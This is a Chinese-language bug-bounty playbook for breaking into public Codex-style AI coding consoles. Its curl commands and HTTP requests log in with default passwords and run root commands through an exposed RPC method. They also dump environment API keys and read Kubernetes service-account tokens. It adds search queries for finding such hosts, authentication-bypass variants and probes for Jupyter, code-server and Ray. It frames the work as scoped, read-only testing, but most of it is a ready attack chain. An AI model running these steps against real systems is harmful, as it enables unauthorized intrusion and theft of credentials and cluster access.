# 云 IDE / Codex 系 AI 编程平台：弱口令→Root RCE→凭证链

> 类型：认证缺陷 + 危险 RPC + 容器/集群凭证链  
> 写不写只认 `vuln-report-format.md`。短表指针用标题搜。

## 0. 先判：登录/RPC ≠ Root RCE / 安全边界

| 现象 | 算成 | 不算 |
|---|---|---|
| 裸默认口登录成功 | 入口 | 未 RCE |
| `command/exec` `id` 为 root | RCE | 只登录 |
| env 有模型 Key 且一次只读 | 凭据链 | 只占位/过期 |
| K8s SA 可读且能问身份 | 集群链 | 只文件存在 |
| 临时通配符实例 | 线索 | 不算持久 |
| 只 `meta/methods` | 能力面 | 不算 |

**安全边界：** 只打当前站；只试这形态控制台的**裸默认口**，不跑字典；命令只 `id`/`hostname`/只读 `cat` 指定路径；不写文件、不挖矿、不扫内网、不爆破；Key 只一次只读验证；不碰真实用户数据、不 DoS、不为同皮开新种子 FOFA。  
**证据：** root `id` + hostname Pod + Key/SA 一次验证 + RPC 方法面；只登录/只 `meta/methods` 不算。  
**假点：** 临时通配符实例随时销毁；只登录没 RPC；模型只口头说执行；RPC 404/全拒；Key 过期；SA 只文件存在。

---

## Codex 系编程台 RPC（短表有指针）

认：公网编程台有 `/tenant-api/login` + `/codex-api/rpc`（或同类租户登录 + Codex RPC）。不是对话口 bash 工具（那枪见 `agent-tool-exec-test.md`），也不是 VS Code 无登录墙读 environ（那枪见 `path-traversal-lfi-test.md`）。

打：当前站。裸默认口拿会话，再 `command/exec` / `fs/*` / `env`。无 Cookie 也试 `meta/methods`。认到只打当前站，禁止开新种子 FOFA。

算成：root 且 hostname 像持久计算面 Pod，并能读出集群 SA 或模型 Key。

假点：通配符证书临时实例随时销毁；只登录没有 RPC；模型只口头说执行了。半条链（只登录）继续挖 RPC，不进短表当打穿。

---

## 1. 模式画像（看到就测）

| 特征 | 示例 |
|------|------|
| 域名/产品 | AI 编程助手、playbook、Codex 系控制台（不钉某一家） |
| 路径 | `/tenant-api/login`、`/codex-api/rpc`、`/tenant-api/*` |
| 框架痕迹 | OpenAI Codex、`@openai/codex`、thread/model RPC |
| 环境 | dev / pre / fat / gray / sandbox（**公网暴露的 DEV 优先扫**，再找生产同构） |
| 默认账密 | 这形态控制台的裸默认口（`admin/admin` 一类），**不是**每站登录框字典 |

**一句话链路：**

```
弱口令/未授权登录 → 租户会话(JWT/Cookie)
  → POST /codex-api/rpc method=command/exec（root）
  → env / fs 读集群 SA + 模型 API Key + 邀请码
  → 额度消耗 / 潜在横向 / 持久化
```

---

## 2. 最小探测矩阵（每个候选 Host）

### 2.1 指纹

```bash
# 登录面
curl -sk -o /dev/null -w "%{http_code}" -X POST "https://HOST/tenant-api/login" \
  -H "Content-Type: application/json" -d '{"username":"x","password":"y"}'

# RPC 面（无 Cookie 时也要看错误形态：401 vs method not found vs 直通）
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -d '{"method":"meta/methods","params":{}}'
```

存活信号：
- 登录返回 JSON（userId / session / 密码错误）而非整站 405 HTML
- RPC 返回 JSON-RPC 形态 / methods 列表 / 未登录明确错误
- 前端标题含 codex / playbook / 编程台

### 2.2 弱口令（登录）

只打**当前站**这形态控制台的裸默认口（`dig-scope` §4.1.1：登录表单字典不当必做）。一眼：

```bash
curl -sk -X POST "https://HOST/tenant-api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin"}' -D -
```

常见：`admin/admin`、`admin/123456`；有 `TENANT_ADMIN_USERNAMES` / 邀请码再当钥匙。没有入口或证伪就停，不磨验证码。

成功：`Set-Cookie: tenant_session=...` 或 body 含 `userId` + 身份 admin。

### 2.3 RCE / 文件 / 元方法（登录后）

```bash
# 方法枚举
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -b "tenant_session=SESSION" \
  -d '{"method":"meta/methods","params":{}}'

# 命令执行（最小证明：id / whoami / hostname）
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -b "tenant_session=SESSION" \
  -d '{"method":"command/exec","params":{"command":["id"]}}'

# 目录 / 读文件
-d '{"method":"fs/readDirectory","params":{"path":"/"}}'
-d '{"method":"fs/readFile","params":{"path":"/etc/os-release"}}'

# 环境变量（密钥）
-d '{"method":"command/exec","params":{"command":["env"]}}'

# 集群 SA（若容器在集群内）
-d '{"method":"command/exec","params":{"command":["cat","/var/run/secrets/kubernetes.io/serviceaccount/token"]}}'
```

**危险方法清单（命中即高价值）：**

| method | 含义 |
|--------|------|
| `command/exec` | 任意命令 |
| `fs/readFile` / `fs/writeFile` / `fs/remove` / `fs/readDirectory` | 文件系统 |
| `meta/methods` | 能力面枚举 |
| `thread/start` / `model/list` | AI 会话与模型（耗 Key） |
| git 相关 RPC | 代码仓读写 |

---

## 3. 危害证明怎么写才硬（SRC）

优先证据顺序：

1. **Root RCE**：`id` → `uid=0(root)`（最小、可复核）
2. **环境与持久服务**：hostname 像计算面 Pod 名 ≠ 随机临时沙箱文案
3. **密钥**：模型 `*_API_KEY`（报告可打码中间段）
4. **集群**：`KUBERNETES_SERVICE_HOST` + SA token 可读
5. **邀请码 / 管理员用户名**：可注册持久账号
6. **RPC 面宽度**：80+ methods 截一段危险列表即可

**边界写清：**
- 是否公网未授权 / 仅弱口令
- 是否 root、是否集群内
- Key 是否可用于外部模型额度消耗
- DEV vs 生产：若只有 DEV，正文标明环境；能找到 **prod 同构** 一并打更稳

**假点再钉一次：** 通配符证书临时实例随时销毁 → 不算打穿。持久计算面 + 凭证链才往下写。半条（只登录无 RPC）继续挖，不按打穿进表。

---

## 4. 资产怎么找

**只打当前站。** 认到 `/tenant-api/login`、`/codex-api/rpc` 就在本 host 打 §2，禁止认到就新开种子、FOFA 全网同皮（hunt-iter 开场；`dig-scope` 一种子闭环）。优质根域只回灌，本种子剩余活面挖完才搜。

下面语句**仅当本任务本种子已经是 Codex / 编程台这条**时，用来翻本种子结果，不是认到同框架就另开工厂：

```
body="/codex-api/rpc" || body="/tenant-api/login"
body="codex-api" && body="tenant"
body="@openai/codex" || body="command/exec"
```

当前站 JS 里的 `tenant-api`、`codex-api`、RPC method、邀请码，跟本站清单，不拿去开新种子。

---

## 5. 同构变体（不要只会 admin/admin）

1. **零认证 RPC**：无 Cookie 直接 `command/exec` / `meta/methods`
2. **注册接口 + 固定邀请码**：env 或前端硬编码 `TENANT_INVITE_CODE`
3. **JWT 弱密钥 / 算法 none**：`tenant_session` 伪造 admin
4. **WebSocket / 另一网关**：同源 Codex 走 WS 推命令
5. **同种子 sibling**：去 `-dev` / 生产 host 只做一眼差分（新 path / 回码变了才升级）。禁止为此开新种子 FOFA
6. **多租户隔离**：普通用户 session 是否也能 `command/exec`（垂直越权 RCE）

---

## 6. 操作纪律

- 命令执行只做 **id / hostname / 只读 cat 指定路径**；禁止破坏性写、挖矿、扫内网爆破
- 密钥写入报告时注意脱敏策略（平台要求完整则贴完整，否则中间打码 + 说明长度）
- 别停在能传能下；本链价值在 **RCE + 密钥 + 集群**
- 半条链（只登录无 RCE）继续挖 RPC

---

## 7. 对照骨架（无实站）

| 项 | 值 |
|----|-----|
| 登录 | `POST /tenant-api/login` 裸默认口 → `tenant_session` |
| RCE | `POST /codex-api/rpc` `command/exec` → root |
| 环境 | 计算面 Pod；集群 API 内网 |
| 链上资产 | 模型 Key、SA token、邀请码、宽 RPC |
| 写不写 | 只认 `vuln-report-format.md`。DEV 是否收录看 SRC 口径；有 prod 同构更稳 |

复现骨架（HOST / SESSION 换成当前站实值）：

```http
POST /tenant-api/login HTTP/1.1
Host: HOST
Content-Type: application/json

{"username":"admin","password":"admin"}
```

```http
POST /codex-api/rpc HTTP/1.1
Host: HOST
Content-Type: application/json
Cookie: tenant_session=SESSION

{"method":"command/exec","params":{"command":["id"]}}
```

---

## 8. 一句话

**公网 Codex 系编程台：当前站先打 `/tenant-api/login` 裸默认口与注册码，再打 `/codex-api/rpc` 的 `command/exec`+`fs/*`+`env`，用 root+集群+API Key 闭环。认到只打当前站，优先持久化生产面。**

## 9. 通用云 IDE / Notebook 面（同站认到再打）

| 面 | 认 | 安全探针 |
|---|---|---|
| Jupyter/JupyterHub | `/tree`、`/api/kernels`、`/api/sessions`、`/api/contents`、`?token=` | 未授权 kernel 执行 marker；只读自有文件 |
| code-server | `/login`、`/proxy/`、`/remote-resource?path=` | 无登录墙读自有 marker；terminal |
| Theia | `/services`、`/api` | 文件/terminal marker |
| RStudio | `/rpc`、`/graphics` | R 执行 marker |
| Zeppelin | `/api/notebook`、`/api/interpreter` | paragraph 执行 marker |
| Kubeflow Notebook | `/notebook/.../api/kernels` | Pod SA |
| Ray Dashboard | `/api/jobs`、`/api/actors` | 自建 marker job；不压集群 |
| MLflow | `/api/2.0/mlflow/...` | artifact 只读；无 RCE |
| Gradio / Streamlit | `/api/predict`、`/run` | 只在有文件/命令 sink 时试 |
| Ollama / Open WebUI | `/api/generate`、`/api/pull` | model list；不拉大模型 |

- **弱认证变体：** Jupyter `?token=` 空/默认；code-server 无登录墙；JWT `none`/弱密钥；固定邀请码；多租户普通用户也能 exec（垂直 RCE）。  
- 只打当前站；只提交一个 marker job/kernel；不持久化、不扫内网、不压集群；用完删自己的测试对象。

## 10. 证据 / 假点 / 红线

| 算成 | 不算 |
|---|---|
| root `id` | 只登录 |
| Key/SA 一次只读验证 | 只 env 字符串 |
| Jupyter/Ray marker 执行 | 只 dashboard |
| 管理 API 他人 app | 只自己 |

**红线：** 当前站；只默认口不跑字典；命令只 `id`/`hostname`/只读 cat；不写/不挖矿/不扫内网/不爆破；Key 一次只读；不碰真实用户数据/不 DoS；不为同皮开新种子 FOFA。  
**报告：** 只认 `vuln-report-format`；写清入口、root/hostname、Key/SA 一次验证、环境（DEV/生产）；只登录/临时实例不写。
